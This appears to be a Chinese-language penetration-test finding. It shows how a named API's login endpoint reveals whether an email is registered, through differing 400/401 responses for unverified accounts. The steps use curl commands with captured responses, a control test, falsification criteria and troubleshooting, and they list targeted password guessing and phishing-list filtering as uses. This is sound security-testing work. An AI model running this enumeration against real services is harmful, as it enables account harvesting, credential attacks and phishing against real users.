# 登录接口账号枚举：`EMAIL_NOT_VERIFIED` 暴露「已注册」

> 实例：https://api.moonex.io/api/v1/auth/login（task#234 / finding_id=3232）。零凭据，两次请求即可判定任意邮箱是否注册。

## 前置条件
- 目标登录接口公网可直连，无验证码、无 Cookie/Token 要求
- 对照需要一个**已注册未验证**的邮箱：多数同类应用允许自助注册（本例 `POST /api/v1/auth/register` 仅需 email + password，201 返回 `requiresVerification:true`）
- `curl -sk --noproxy '*'` 直连（经平台 mitm 代理会被改写/注入挑战页 → 全阴性假结论），串行 ≥1.5s

## 步骤 1：阴性基线（不存在的账号）
```bash
curl -sk --noproxy '*' -X POST "https://<HOST>/api/v1/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"nouser_zz99@example.com","password":"QaTest!2345x"}' \
  -w '\n[HTTP:%{http_code}]\n'
```
```http
HTTP/2 401
{"success":false,"error":"Invalid email or password","code":"INVALID_CREDENTIALS"}
```

## 步骤 2：建立对照账号（自助注册，未验证态）
```bash
curl -sk --noproxy '*' -X POST "https://<HOST>/api/v1/auth/register" \
  -H 'Content-Type: application/json' \
  -d '{"email":"qa<ts>@example.com","password":"QaTest!2345x"}' \
  -w '\n[HTTP:%{http_code}]\n'
```
```http
HTTP/2 201
{"success":true,"message":"Registration successful. Please verify your email.","requiresVerification":true}
```

## 步骤 3：★主判据 —— 已注册未验证的响应明显不同
```bash
curl -sk --noproxy '*' -X POST "https://<HOST>/api/v1/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"qa<ts>@example.com","password":"QaTest!2345x"}' \
  -w '\n[HTTP:%{http_code}]\n'
```
```http
HTTP/2 400
{"success":false,"error":"Please verify your email address","code":"EMAIL_NOT_VERIFIED","requiresVerification":true}
```

三条独立差异同时成立，无需任何凭据：

| 维度 | 不存在账号 | 已注册未验证 |
|---|---|---|
| HTTP 状态码 | 401 | 400 |
| `code` 字段 | `INVALID_CREDENTIALS` | `EMAIL_NOT_VERIFIED` |
| 文案语义 | Invalid email or password | Please verify your email address |

且响应头 `access-control-allow-origin: *`，任意浏览器页面可跨域调用，单次成本极低。

## 步骤 4：对照组 —— 证明这是实现遗漏而非全局设计
```bash
for e in "qa<ts>@example.com" "nouser_zz99@example.com"; do
  curl -sk --noproxy '*' -X POST "https://<HOST>/api/v1/auth/forgot-password" \
    -H 'Content-Type: application/json' -d "{\"email\":\"$e\"}" -w '\n[%{http_code}]\n'
done
```
```http
HTTP/2 200
{"success":true,"message":"If an account exists with this email, a password reset link has been sent."}
HTTP/2 200
{"success":true,"message":"If an account exists with this email, a password reset link has been sent."}
```
判据：同一套 Zod + 统一错误结构下，`forgot-password` 明确做了反枚举（两次同码同文案），而 `login` 没有 ⇒ 差异属实现遗漏，可作为「该修但没修」的定性依据。

---

## 用途与边界
- **已证实**：零凭据判定任意邮箱是否在该 API 注册 → 可精筛有效账号，用于定向口令验证（注意预算）或钓鱼名单筛选。
- **已证实**：`/api/v1/auth/register` 零门槛（仅 email+password，无验证码/邀请码），注册后必须邮箱验证才发 token，因此拿不到会话。
- **未证实（不要下结论）**：本次只各发一次，**未测速率/锁定**，不得主张「无限速暴力破解」；未获得 token，未测 `/api/v1/orders`、`/api/v1/auth/me` 的对象级授权。

## 证伪条件
若 `login` 对「不存在账号」与「已注册未验证账号」返回**同一** HTTP 状态码与**同一** `code`/文案，则本结论不成立。
（变体注意：有些实现在验证后才返回 `EMAIL_NOT_VERIFIED`，即先校验口令；此时只能用「配对口令」法测试，否则测到的只是口令错误。）

## 失败常见原因
| 现象 | 原因 |
|---|---|
| 两次都 401 / 同一文案 | 该应用已统一错误响应（正解），或无「未验证态」分支；换方式（register 201/409、send-code 409/200）再找 oracle |
| 两次都 429 | 有频控，先降速；不要在此结论下写「无限速」 |
| 000 / TLS EOF / 空 body | 没加 `--noproxy '*'` |
| register 回 500/409 | 邮箱域被黑名单或已注册；换一次性邮箱域，或改用已有自建账号 |